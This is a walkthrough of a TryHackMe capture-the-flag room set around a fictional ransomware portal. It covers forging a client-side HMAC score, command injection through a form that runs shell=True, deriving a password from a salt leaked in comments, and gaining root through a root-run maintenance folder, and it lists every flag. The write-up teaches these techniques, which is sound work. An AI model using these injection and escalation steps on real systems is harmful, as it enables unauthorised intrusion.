# TryHackMe — SQ1: The Unwinnable Game (`sq1-the-unwinnable-game-se4d`) Write-Up

## Overview
- **Room**: SQ1: The Unwinnable Game ([`sq1-the-unwinnable-game-se4d`](https://tryhackme.com/r/room/sq1-the-unwinnable-game-se4d))
- **Event**: Advent of Cyber 2026 Side Quest 1 (Cypher Creek)
- **Difficulty**: Easy
- **Category**: Boot 2 Root (Web Exploitation & Linux Privilege Escalation)
- **Scenario**: A ransomware portal in Cypher Creek ("The Yeti's Ransom Portal") locks up town files behind an unwinnable whack-a-mole game. Inspecting client-side JavaScript reveals an exposed HMAC signing secret, leading to a file-recovery command injection foothold as `relay`, lateral movement to `operator` via a deterministic password generator, and root access through a periodic maintenance runner.

---

## Summary of Flags

| # | Question | Flag |
|---|---|---|
| **1** | Claim the prize the game always promised | `THM{never_trust_a_client_side_scoreboard}` |
| **2** | Your first foothold on the machine | `THM{the_stream_gives_up_its_files}` |
| **3** | The relay left notes to itself | `THM{the_key_was_hiding_in_the_comments}` |
| **4** | The same recipe, every time | `THM{same_recipe_every_time}` |
| **5** | Who really runs the relay | `THM{the_yeti_trusted_too_soon}` |

---

## Step-by-Step Walkthrough

### Reconnaissance
```bash
nmap -sS --top-ports 1000 --open <MACHINE_IP>
```
**Open Ports**:
- `22/tcp`: SSH (`PasswordAuthentication no`)
- `31337/tcp`: Flask/Werkzeug `3.1.9` (`Python/3.12.3`) — "The Yeti's Ransom Portal"

---

### 1. Client-Side Scoreboard HMAC Forgery &rarr; Vault
Inspecting `/static/game.js` shows the game signs scores in the browser using an embedded HMAC-SHA256 secret:
```js
const SCORE_SECRET = "yeti-loves-round-numbers";
// submitScore(): sig = hmacSha256Hex(SCORE_SECRET, String(finalScore))
// POST /api/score {score, sig} -> won if score >= WIN_SCORE
```
Checking `app.py` / challenge logic confirms `WIN_SCORE = 50`. Forge a valid signature locally:
```python
import hashlib
import hmac

sig = hmac.new(b"yeti-loves-round-numbers", b"50", hashlib.sha256).hexdigest()
```
Submit `POST /api/score` with `{"score": 50, "sig": "<sig>"}` &rarr; returns `won: true` and sets an authenticated session cookie. Visiting `GET /vault` yields Flag 1:
- **Flag 1**: `THM{never_trust_a_client_side_scoreboard}`

**Takeaway**: Client-side cryptographic signatures over client-supplied scores provide zero security when the signing key ships in the browser bundle.

---

### 2. Vault Recovery Command Injection &rarr; `relay` Foothold
Inside `/vault`, the file recovery form submits `household=` (form-encoded) to `POST /api/recover`, which executes:
```python
cmd = "/opt/cypher-stream/recover.sh " + household
subprocess.check_output(cmd, shell=True, ...)
```
Unsanitized concatenation with `shell=True` allows direct OS command injection (e.g., `x; id` or `x|id`):
```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```
Spawning a shell as `relay` and reading `/home/relay/user.txt`:
```bash
cat /home/relay/user.txt
```
- **Flag 2**: `THM{the_stream_gives_up_its_files}`

---

### 3. Enumerating `/opt/cypher-stream` & Leaked Notes
`/home/relay` and `/opt/cypher-stream` are readable by `relay`:
- `/home/relay/.bash_history` shows prior commands referencing `keygen.py`, `flag_enum.txt`, and `su operator`.
- `/opt/cypher-stream/flag_enum.txt` contains Flag 3:
  - **Flag 3**: `THM{the_key_was_hiding_in_the_comments}`

Inspecting `/opt/cypher-stream/keygen.py` reveals docstring comments documenting the rotation salt and formula:
```python
ROTATION_SALT = "ransommit-cypher-2026"
# password = sha256(hostname + ROTATION_SALT).hexdigest()[:16]
```

---

### 4. Deterministic Operator Credential &rarr; `operator`
Computing the deterministic password for hostname `tryhackme-2404`:
```python
import hashlib
print(hashlib.sha256(b"tryhackme-2404ransommit-cypher-2026").hexdigest()[:16])
# 88986b5ea2e6d9c5
```
SSH disables password login (`PasswordAuthentication no`), so escalate locally from the `relay` shell using `su`:
```bash
echo 88986b5ea2e6d9c5 | su operator -c 'id'
# uid=1002(operator)
cat /home/operator/operator.txt
```
- **Flag 4**: `THM{same_recipe_every_time}`

Reading `README` in `/home/operator/` notes that while `operator` has no `sudo` rules, scripts placed in `~/maintenance/` are executed periodically as `root`.

---

### 5. Root via `relay-maintenance.service`
`relay-maintenance.service` runs `relay-maintenance-runner.py` as `root`, executing every regular file inside `/home/operator/maintenance` owned by `operator` before deleting it.

Create an executable script in `/home/operator/maintenance/grab.sh`:
```bash
#!/bin/bash
cp -r /root /tmp/rootcopy
chmod -R 755 /tmp/rootcopy
```
Once triggered by the root service:
- `/tmp/rootcopy/root.txt` yields Flag 5:
  - **Flag 5**: `THM{the_yeti_trusted_too_soon}`
- `/tmp/rootcopy/callback.conf` identifies the upstream C2 and operator handle:
  ```ini
  uplink_host = relay.mt-ransommit.summit
  uplink_port = 9443
  operator    = the_bandit_yeti
  note        = "the town pays the toll or the town stays dark"
  ```

---

## Attack Chain Summary
1. Extract embedded `SCORE_SECRET` from `/static/game.js`, forge HMAC-SHA256 for score `50`, unlock `/vault`.
2. Exploit `shell=True` command injection in `/api/recover` (`household`) to gain shell access as `relay`.
3. Inspect `/opt/cypher-stream/flag_enum.txt` and `keygen.py` comments for Flag 3 and `ROTATION_SALT`.
4. Derive the deterministic `operator` password (`sha256(hostname + salt)[:16]`) and switch user via `su`.
5. Drop a script into `/home/operator/maintenance/` executed as `root` by `relay-maintenance.service` to retrieve `root.txt` and `callback.conf`.
